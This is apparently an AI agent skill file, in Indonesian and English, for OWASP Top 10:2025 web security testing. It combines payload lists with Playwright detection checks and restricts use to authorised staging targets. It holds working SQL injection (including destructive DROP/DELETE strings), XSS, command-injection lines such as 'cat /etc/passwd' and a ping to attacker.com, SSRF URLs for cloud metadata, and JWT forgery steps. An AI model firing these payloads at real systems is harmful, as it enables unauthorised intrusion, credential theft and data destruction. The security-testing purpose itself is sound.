---
name: security-testing-patterns
description: Payload library + pattern detection untuk security testing aplikasi web (OWASP Top 10:2025). Pakai saat menjalankan `/imp.security` untuk generate test spec security-focused. Berisi payload SQL injection, XSS, IDOR, auth bypass, dll + cara detect successful exploit dari response.
---

# Security Testing Patterns — OWASP Top 10:2025

Skill ini berisi payload library dan detection pattern untuk security testing **black-box** aplikasi web. Setiap kategori OWASP punya:
- **Payload list** — input malicious untuk di-inject
- **Detection pattern** — cara verifikasi exploit sukses (response indicator)
- **Severity baseline** — CVSS-style level
- **Remediation hint** — singkat, untuk dimention di report

## ⚠️ ATURAN WAJIB SEBELUM TEST

1. **Authority**: WAJIB ada izin tertulis dari pemilik aplikasi sebelum test. `/imp.security` Langkah 1 verify ini.
2. **Target**: HANYA staging/dev/localhost. Production target di-hard-block oleh `/imp.security` Langkah 1.
3. **Destructive payload**: payload yang bisa modify/delete data (mis. `'; DROP TABLE--`, `UPDATE users SET admin=1--`) **DEFAULT off**. Aktifkan via flag `--destructive` di `/imp.security`.
4. **Tidak ada bypass detection**: kit ini bukan untuk evade WAF/IDS. Kalau target punya security control yang block test, **lapor di report sebagai positive finding** (security control bekerja), jangan coba bypass.

## Peta OWASP Top 10 2021 → 2025

Kit ini memakai **OWASP Top 10:2025**. Nomor kategori **bergeser** — jangan menyalin kode dari laporan/ID test lama tanpa memetakan ulang. Verifikasi daftar final di https://owasp.org/Top10/ sebelum dipakai di laporan resmi.

| 2025 | Kategori | 2021 |
|---|---|---|
| A01 | Broken Access Control | A01; + SSRF dari A10 |
| A02 | Security Misconfiguration | A05 |
| A03 | Software Supply Chain Failures | A06 diperluas |
| A04 | Cryptographic Failures | A02 |
| A05 | Injection | A03 |
| A06 | Insecure Design | A04 |
| A07 | Authentication Failures | A07 |
| A08 | Software or Data Integrity Failures | A08 |
| A09 | Security Logging & Alerting Failures | A09 |
| A10 | Mishandling of Exceptional Conditions | baru |

ID test lama `SEC<NN>-<cat>` (2021) → ganti `<cat>` memakai kolom kanan → kiri: A03→A05, A05→A02, A02→A04, A04→A06, A06→A03, A10→A01.

## Kategori OWASP Top 10:2025

### A01 — Broken Access Control (2021: A01; + SSRF dari A10)

**Skenario**: user bisa akses resource yang seharusnya tidak boleh.

**Payload techniques**:

1. **IDOR (Insecure Direct Object Reference)**
   - URL path: `/api/users/123` → coba `/api/users/124`, `/api/users/1`, `/api/users/0`, `/api/users/-1`
   - URL query: `?user_id=123` → increment/decrement
   - Form hidden field: `<input name="user_id" value="123">` → tampering via DevTools
   - Detection: kalau dapat response `200` dengan data milik user lain → vuln. Kalau dapat `403`/`404` → safe.

2. **Force Browse**
   - Coba akses `/admin`, `/admin/dashboard`, `/api/admin/users` tanpa role admin
   - Coba akses `/user/{other-id}/profile` tanpa permission
   - Detection: response `200` dengan content admin-only → vuln. `403`/redirect ke login → safe.

3. **Method Tampering**
   - Endpoint `GET /api/users/123` punya `DELETE /api/users/123` yang seharusnya admin-only?
   - Coba HTTP verb lain: `PUT`, `DELETE`, `PATCH` di endpoint yang biasanya `GET`
   - Detection: action ke-execute (data berubah, dapat 200/204) → vuln. `405 Method Not Allowed` → safe.

4. **Cookie/JWT Manipulation**
   - Edit cookie `role=user` → `role=admin`
   - JWT: decode payload, ubah `role` claim, re-sign dengan key kosong (`alg: none`)
   - Detection: action admin sukses → vuln. Token rejected → safe.

**Severity**: HIGH (Critical kalau bisa akses data sensitive seperti finance, PII)

**Remediation hint**: server-side authorization check di setiap endpoint, jangan hanya filter di UI; pakai role-based access control (RBAC) yang ke-validate di backend.

#### SSRF (digabung ke A01 di 2025, sebelumnya A10:2021)

**Skenario SSRF**: aplikasi fetch URL dari user input → bisa di-trick fetch internal endpoint.

**Payload techniques**:

1. **URL Parameter Injection**
   - Form yang accept URL (mis. webhook, image URL, oauth callback): submit URL internal
   - Payload:
     ```
     http://localhost:22 (SSH)
     http://127.0.0.1:8080
     http://169.254.169.254/latest/meta-data/ (AWS metadata)
     http://internal-api.local/admin
     file:///etc/passwd
     ```
   - Detection: response include data internal (mis. AWS credentials dari metadata service) → critical vuln

**Severity**: HIGH-CRITICAL (kalau bisa akses cloud metadata)

**Remediation hint**: whitelist domain yang boleh di-fetch, block internal IP range (RFC1918), block `file://`, `gopher://`, `dict://` schemes.

---

### A02 — Security Misconfiguration (2021: A05)

**Skenario**: server config exposing info atau fitur lemah default.

**Payload techniques**:

1. **Security Headers Check**

   Headers yang harus ada:
   - `Content-Security-Policy` (CSP)
   - `Strict-Transport-Security` (HSTS) — HTTPS only
   - `X-Frame-Options: DENY` atau `SAMEORIGIN` (anti clickjacking)
   - `X-Content-Type-Options: nosniff`
   - `Referrer-Policy: no-referrer` atau `strict-origin`
   - `Permissions-Policy` (untuk control browser features)

   **Detection** (Playwright `response.headers()`):
   ```typescript
   const response = await page.goto(baseURL);
   const headers = response.headers();
   if (!headers['content-security-policy']) → MEDIUM finding
   if (!headers['strict-transport-security']) → HIGH finding
   if (!headers['x-frame-options']) → MEDIUM finding (clickjacking risk)
   ```

2. **Error Stack Trace Exposure**
   - Trigger error: invalid input, malformed JSON, SQL syntax
   - Detection: response 500 dengan stack trace (line number, file path, framework version) → info disclosure

3. **Default Credentials**
   - Coba login: `admin/admin`, `admin/password`, `root/root`, `test/test`
   - Detection: login sukses → critical vuln

4. **Directory Listing**
   - Akses `/uploads/`, `/static/`, `/files/`
   - Detection: HTML index of files → info disclosure

5. **Debug Endpoint Exposed**
   - Cek `/debug`, `/.git/config`, `/phpinfo.php`, `/server-status`, `/api/docs`, `/swagger`
   - Detection: endpoint accessible tanpa auth → info disclosure (Swagger pakai auth → safe)

**Severity**: MEDIUM (Critical untuk default credentials, info disclosure stack trace)

**Remediation hint**: enable security headers via middleware (Helmet for Express, equivalent untuk framework lain), disable debug mode di production, sanitize error response.

---

### A03 — Software Supply Chain Failures (2021: A06 diperluas)

**Skenario**: komponen, dependency, atau aset pihak ketiga yang dipakai aplikasi punya celah dikenal, tidak terawat, atau bisa diganti di luar kendali pemilik aplikasi.

**Approach**: cakupan 2025 lebih luas dari "komponen usang" — termasuk dependency, build pipeline, artefak, dan pihak ketiga. Analisis SCA/SBOM & pipeline ranah dev (skill `codebase-security-guide`, `dev-phase-security-guide`). Untuk QA black-box, cek:

1. **Server header disclosure**: response header `Server: Apache/2.2.x` atau `X-Powered-By: PHP/5.6` → reveal version → cross-reference CVE database
2. **Script pihak ketiga tanpa Subresource Integrity**: `<script src="https://cdn…">` / `<link rel="stylesheet" href="https://cdn…">` tanpa atribut `integrity` → aset bisa diganti di CDN. Playwright: `page.locator('script[src^="http"]:not([integrity])')`.
3. **Known framework path**: `/wp-admin` (WordPress), `/admin` dengan Drupal/Joomla pattern → version detection

**Severity**: depends on CVE — INFO finding (suggest dev team review)

**Remediation hint**: hide server version header, regular dependency update, run `npm audit` / `composer audit` di CI.

---

### A04 — Cryptographic Failures (2021: A02)

**Skenario**: data sensitive terekspos karena enkripsi lemah/tidak ada.

**Payload techniques**:

1. **HTTP vs HTTPS**
   - Coba akses `http://target.com/login` (downgrade dari https)
   - Detection: form submit ke HTTP → password kirim plaintext → vuln. Auto-redirect ke HTTPS + HSTS header → safe.

2. **Sensitive Data di URL**
   - Cek apakah token/password/PII pernah muncul di URL query (`?token=...`, `?password=...`)
   - URL ke-log di server access log + browser history
   - Detection: parameter sensitive di URL → vuln (medium-high tergantung data). POST body → safe.

3. **Cookie Security Attributes**
   - Inspect `Set-Cookie` header untuk session cookie:
     - `Secure` flag → cookie hanya kirim via HTTPS?
     - `HttpOnly` flag → cookie tidak bisa di-akses JS?
     - `SameSite=Strict` atau `Lax` → CSRF protection?
   - Detection: missing `Secure`/`HttpOnly` → vuln. Lengkap → safe.

4. **TLS Version & Cipher**
   - Tools eksternal (testssl.sh, nmap --script ssl-enum-ciphers) — out of scope untuk Playwright
   - Skip di kit ini, mention sebagai recommendation di report

**Severity**: MEDIUM-HIGH (HIGH kalau credentials/finance data)

**Remediation hint**: enforce HTTPS + HSTS, set Secure/HttpOnly/SameSite di session cookie, jangan kirim sensitive data di URL.

---

### A05 — Injection (2021: A03)

**Skenario**: input user di-eksekusi sebagai code di server.

**Payload techniques**:

1. **SQL Injection**

   **Detection payload (read-only, default ON)**:
   ```
   '
   "
   ' OR '1'='1
   ' OR 1=1--
   admin'--
   ' UNION SELECT NULL--
   ' AND SLEEP(5)--      (time-based, butuh tunggu 5 detik)
   1' OR '1'='1' /*
   ```

   **Destructive payload (`--destructive` flag wajib)**:
   ```
   '; DROP TABLE users--
   '; UPDATE users SET admin=1 WHERE id=1--
   '; DELETE FROM users WHERE id=1--
   ```

   **Detection**:
   - Error message SQL muncul di response (`SQL syntax error`, `unterminated quoted string`, `ORA-`, `PostgreSQL`, `MySQL`) → high confidence vuln
   - Time-based: response delay 5+ detik dengan payload `SLEEP(5)` → vuln
   - Boolean-based: response berbeda untuk `' AND 1=1--` vs `' AND 1=2--` → vuln
   - Login bypass: `admin'--` sukses login tanpa password → critical vuln

2. **XSS (Cross-Site Scripting)**

   **Reflected XSS payload**:
   ```html
   <script>alert(1)</script>
   <img src=x onerror=alert(1)>
   <svg onload=alert(1)>
   "><script>alert(1)</script>
   javascript:alert(1)
   <body onload=alert(1)>
   <iframe src=javascript:alert(1)>
   ```

   **Stored XSS** (more dangerous): submit payload ke form (comment, profile, dll) → buka halaman lain yang render data tsb → cek apakah `alert(1)` jalan.

   **DOM XSS**: payload di URL fragment (`#<script>...`) atau parameter yang di-render via `innerHTML`.

   **Detection**:
   - Payload muncul **as-is** di HTML response (tidak di-escape) → vuln
   - Pakai `page.on('dialog', dialog => ...)` di Playwright untuk catch `alert()` jalan
   - CSP header: kalau ada strong CSP (`script-src 'self'`) → mitigated

3. **Command Injection** (kalau aplikasi eksekusi shell command)

   **Payload**:
   ```
   ; cat /etc/passwd
   | whoami
   $(whoami)
   `whoami`
   && ping -c 1 attacker.com
   ```

   **Detection**: response ada output command (`root:x:0:0`, hostname, dll) → vuln. Untuk blind: time-based via `; sleep 5` → response delay → vuln.

4. **NoSQL Injection** (MongoDB)

   **Payload**:
   ```json
   {"username": {"$ne": null}, "password": {"$ne": null}}
   {"username": "admin", "password": {"$gt": ""}}
   ```

5. **LDAP Injection**

   **Payload**:
   ```
   *)(uid=*
   admin)(&(password=*
   ```

**Severity**: CRITICAL (untuk SQL injection yang berhasil — full database access)

**Remediation hint**: parameterized query (prepared statement), jangan concat user input ke query string. Untuk XSS: output encoding (`htmlspecialchars`, React auto-escape, dll), CSP header. Untuk command injection: jangan eksekusi shell dari user input — pakai library API.

---

### A06 — Insecure Design (2021: A04)

**Skenario**: business logic flaw — bukan implementation bug, tapi design flaw.

**Payload techniques**:

1. **Race Condition**
   - Action yang seharusnya hanya bisa 1x (mis. claim voucher, withdraw saldo) — coba submit 2x paralel
   - Detection: kalau 2 request sukses (claim 2 voucher dari 1 entitlement) → vuln

2. **Negative Quantity / Boundary Bypass**
   - Form quantity: input `-1`, `0`, `999999999`
   - Pricing: kalau quantity `-1` × price = negative total → user dapat refund tanpa beli? → critical vuln

3. **Multi-step Workflow Skip**
   - Wizard step 1 → 2 → 3 (payment) → 4 (confirm). Coba skip ke step 4 langsung.
   - Detection: kalau step 4 accept tanpa step 3 (payment) → free product

4. **Mass Assignment**
   - Form profile update kirim `{name, email}`, tapi user tampering body kirim `{name, email, role: "admin"}`
   - Detection: backend accept extra field → privilege escalation

**Severity**: HIGH (Critical kalau ada finance impact)

**Remediation hint**: server-side validation business rules, idempotency token, explicit field whitelist (jangan auto-bind semua field dari request).

---

### A07 — Authentication Failures (2021: A07)

**Skenario**: weak auth implementation.

**Payload techniques**:

1. **Brute Force Login**
   - Submit form login dengan password list lemah: 100x percobaan
   - **Default**: cuma 10 percobaan untuk avoid lock account
   - Detection: kalau bisa 10x submit tanpa rate limit / CAPTCHA / account lock → vuln

2. **Username Enumeration**
   - Compare error message untuk username valid vs invalid:
     - Username valid + password salah: "Password salah"
     - Username invalid: "Username tidak ditemukan"
   - Detection: error message berbeda → username enum vuln

3. **Session Fixation**
   - Capture session ID **sebelum** login
   - Login dengan credentials valid
   - Cek apakah session ID masih sama setelah login
   - Detection: session ID tidak rotate → vuln

4. **Weak Password Policy**
   - Coba register dengan password: `12345`, `password`, `aaa`
   - Detection: accept → policy lemah

5. **Password Reset Token Predictable**
   - Request password reset 2x → cek token
   - Detection: token sequential atau timestamp-based → predictable → vuln

6. **JWT Tampering**
   - Decode JWT (base64 split di `.`)
   - Edit payload (mis. `sub: "admin"`)
   - Re-sign dengan key kosong (`alg: none` attack)
   - Detection: server accept → critical vuln

**Severity**: HIGH-CRITICAL

**Remediation hint**: rate limiting login, CAPTCHA setelah 3-5 fail, session ID rotation post-login, strong password policy (NIST 800-63B), JWT signature verification.

---

### A08 — Software or Data Integrity Failures (2021: A08)

**Skenario**: integrity check missing.

**Payload techniques**:

1. **CSRF (Cross-Site Request Forgery)**
   - Identify state-changing endpoint (POST/PUT/DELETE)
   - Coba submit dari Origin yang berbeda (set Referer/Origin manual via Playwright `page.setExtraHTTPHeaders`)
   - Cek apakah ada `_token` / CSRF token di form
   - Detection: action sukses dari cross-origin tanpa token → vuln. Form punya CSRF token + SameSite cookie → safe.

2. **JSON Schema Validation Missing**
   - Submit request dengan extra field (`{"role": "admin"}`)
   - Submit dengan type berbeda (`{"age": "abc"}` padahal expect number)
   - Detection: server accept invalid → potential vuln

**Severity**: HIGH untuk CSRF, MEDIUM untuk schema bypass

**Remediation hint**: CSRF token di setiap form mutating, SameSite cookie, validate request body schema di server.

---

### A09 — Security Logging & Alerting Failures (2021: A09)

**Out of scope** untuk black-box testing. Skip — sebut di report sebagai "untested, butuh log review dengan ops team".

---

### A10 — Mishandling of Exceptional Conditions (baru di 2025)

**Skenario**: aplikasi salah menangani kondisi tidak normal — error, timeout, input di luar dugaan, kegagalan sebagian — sehingga **gagal terbuka** (fail-open), status jadi tidak konsisten, atau detail internal bocor.

**Payload techniques**:

1. **Fail-open saat dependensi gagal**
   - Simulasikan layanan eksternal gagal/timeout (`page.route(…, r => r.abort("timedout"))` atau `route.fulfill({ status: 503 })`) pada titik otorisasi/validasi: SSO SIAPKerja, cek OSS/WLKP, layanan TTE, SIMPONI.
   - Detection: proses tetap lanjut seolah lolos (akun aktif, dokumen terbit, status Lunas) → vuln. Proses berhenti dengan pesan jelas & status tidak berubah → safe.

2. **Kegagalan sebagian (partial failure)**
   - Aksi massal / multi-langkah gagal di tengah (TTE beberapa pengajuan, satu item gagal; unggah beberapa dokumen, satu gagal).
   - Detection: sebagian item berubah status tanpa rollback/penanda, atau UI melaporkan sukses penuh → vuln.

3. **Unhandled exception & detail error**
   - Kirim tipe/format tak terduga lewat API langsung: string ke field angka, array ke field skalar, JSON rusak, body kosong, header `Content-Type` salah, parameter sangat panjang.
   - Detection: `500` dengan stack trace / nama tabel / path file / versi framework → vuln (lihat juga A02). `4xx` dengan pesan generik → safe.

4. **Callback / push di luar urutan**
   - Kirim ulang atau terlambat ke endpoint callback (mis. push NTPN SIMPONI duplikat, terlambat, untuk billing kedaluwarsa) — hanya ke **simulator** staging.
   - Detection: status berubah dua kali / berubah dari status final → vuln.

**Severity**: MEDIUM-HIGH (HIGH/CRITICAL bila fail-open menyentuh akses, uang, atau dokumen legal)

**Remediation hint**: default deny saat dependensi gagal; transaksi/rollback atau penanda status per item untuk aksi massal; handler error global yang mengembalikan pesan generik + correlation ID; idempotency key untuk callback.

---

## Detection Pattern Helper

Pakai pattern berikut di Playwright spec:

```typescript
// SQL injection — error-based detection
const response = await page.goto(`${baseURL}/users?id=' OR '1'='1`);
const body = await response.text();
const sqlErrors = [
  /SQL syntax/i,
  /unterminated quoted string/i,
  /PostgreSQL/i,
  /MySQL/i,
  /ORA-\d{5}/,  // Oracle
];
const found = sqlErrors.some(r => r.test(body));
expect(found).toBe(false);  // kalau true → vuln

// XSS reflected — payload muncul as-is
await page.goto(`${baseURL}/search?q=<script>alert(1)</script>`);
const html = await page.content();
expect(html).not.toContain('<script>alert(1)</script>');  // kalau ada → vuln

// XSS — alert dialog detection
let dialogTriggered = false;
page.on('dialog', async (dialog) => {
  dialogTriggered = true;
  await dialog.dismiss();
});
await page.goto(`${baseURL}/search?q=<script>alert(1)</script>`);
expect(dialogTriggered).toBe(false);

// Security headers
const response = await page.goto(baseURL);
const headers = response.headers();
expect(headers['x-frame-options']).toBeTruthy();
expect(headers['content-security-policy']).toBeTruthy();
expect(headers['strict-transport-security']).toBeTruthy();
```

## Test ID Convention

Format: `SEC<NN>-<OWASP-cat>` di test name.

Contoh:
- `SEC01-A05 Login form rentan SQL injection`
- `SEC02-A05 Search input rentan reflected XSS`
- `SEC03-A01 IDOR di endpoint /api/users/:id`
- `SEC04-A07 Brute force login tidak ada rate limit`
- `SEC05-A02 Security headers (CSP, HSTS) missing`
- `SEC06-A10 Dokumen tetap terbit saat layanan TTE timeout (fail-open)`

## Aturan Generate Test

1. **Read-only first** — default semua payload non-destructive (SELECT, alert, IDOR check). Destructive payload (DROP, UPDATE, DELETE injection) HANYA aktif kalau user pakai flag `--destructive`.
2. **Per-finding test case** — 1 vuln check = 1 `test()` block, supaya report jelas mapping per finding.
3. **Confidence level** — kalau detection ambiguous (mis. response lambat tapi tidak yakin time-based SQLi), set status `Suspicious` di report (bukan `Vulnerable`), suggest manual verification.
4. **No bypass** — kalau payload di-block oleh WAF/security control, **lapor sebagai positive finding** ("Security control bekerja"), jangan coba evasion.
